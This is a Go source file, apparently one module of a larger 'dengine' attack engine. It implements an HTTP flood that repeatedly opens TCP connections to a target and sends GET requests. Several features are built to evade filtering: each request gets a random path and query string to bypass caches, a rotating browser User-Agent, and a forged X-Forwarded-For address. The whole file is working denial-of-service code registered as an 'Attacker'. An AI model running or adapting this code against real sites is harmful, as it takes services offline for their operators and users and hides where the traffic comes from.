package methods

import (
	"fmt"
	"net"
	"strings"
	"sync/atomic"
	"time"

	"dengine/internal/engine"
	"dengine/internal/netutil"
)

var defaultPaths = []string{"/", "/index.php", "/search?q=", "/api/", "/login", "/?id="}

var userAgents = []string{
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
	"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
}

func init() {
	engine.Register("http", false, func() engine.Attacker { return &HTTPFlood{} })
}

// HTTPFlood sends HTTP GET requests over fresh TCP connections.
type HTTPFlood struct {
	addr    string
	hostHdr string
	paths   []string
	timeout time.Duration
	closed  atomic.Bool
}

func (h *HTTPFlood) Setup(cfg *engine.Config) error {
	h.addr = netutil.JoinHostPort(cfg.Target, cfg.Port)
	h.hostHdr = cfg.Target
	if cfg.Port != 80 {
		h.hostHdr = netutil.JoinHostPort(cfg.Target, cfg.Port)
	}
	h.timeout = time.Duration(clampInt(cfg.IntOpt("timeout_ms", 3000), 50, 60000)) * time.Millisecond

	if raw := cfg.StringOpt("paths", ""); raw != "" {
		for _, p := range strings.Split(raw, ",") {
			if p = strings.TrimSpace(p); p != "" {
				h.paths = append(h.paths, p)
			}
		}
	}
	if len(h.paths) == 0 {
		h.paths = defaultPaths
	}
	return nil
}

func (h *HTTPFlood) buildRequest() []byte {
	path := h.paths[int(netutil.RandBigInt(int64(len(h.paths))))]
	if strings.HasSuffix(path, "=") || strings.HasSuffix(path, "?") {
		path += netutil.RandString(8)
	}
	var sb strings.Builder
	sb.Grow(512)
	fmt.Fprintf(&sb, "GET %s HTTP/1.1\r\n", path)
	fmt.Fprintf(&sb, "Host: %s\r\n", h.hostHdr)
	fmt.Fprintf(&sb, "User-Agent: %s\r\n", userAgents[int(netutil.RandBigInt(int64(len(userAgents))))])
	sb.WriteString("Accept: */*\r\n")
	sb.WriteString("Accept-Encoding: gzip, deflate\r\n")
	sb.WriteString("Cache-Control: no-cache\r\n")
	ip := netutil.RandIPv4()
	fmt.Fprintf(&sb, "X-Forwarded-For: %d.%d.%d.%d\r\n", ip[0], ip[1], ip[2], ip[3])
	sb.WriteString("Connection: close\r\n")
	sb.WriteString("\r\n")
	return []byte(sb.String())
}

func (h *HTTPFlood) Strike(wid int) (int, error) {
	if h.closed.Load() {
		return 0, net.ErrClosed
	}
	req := h.buildRequest()
	d := net.Dialer{Timeout: h.timeout}
	conn, err := d.Dial("tcp", h.addr)
	if err != nil {
		return 0, err
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(h.timeout))
	if _, err := conn.Write(req); err != nil {
		return 0, err
	}
	buf := make([]byte, 512)
	_, _ = conn.Read(buf)
	return len(req), nil
}

func (h *HTTPFlood) Close() {
	h.closed.Store(true)
}
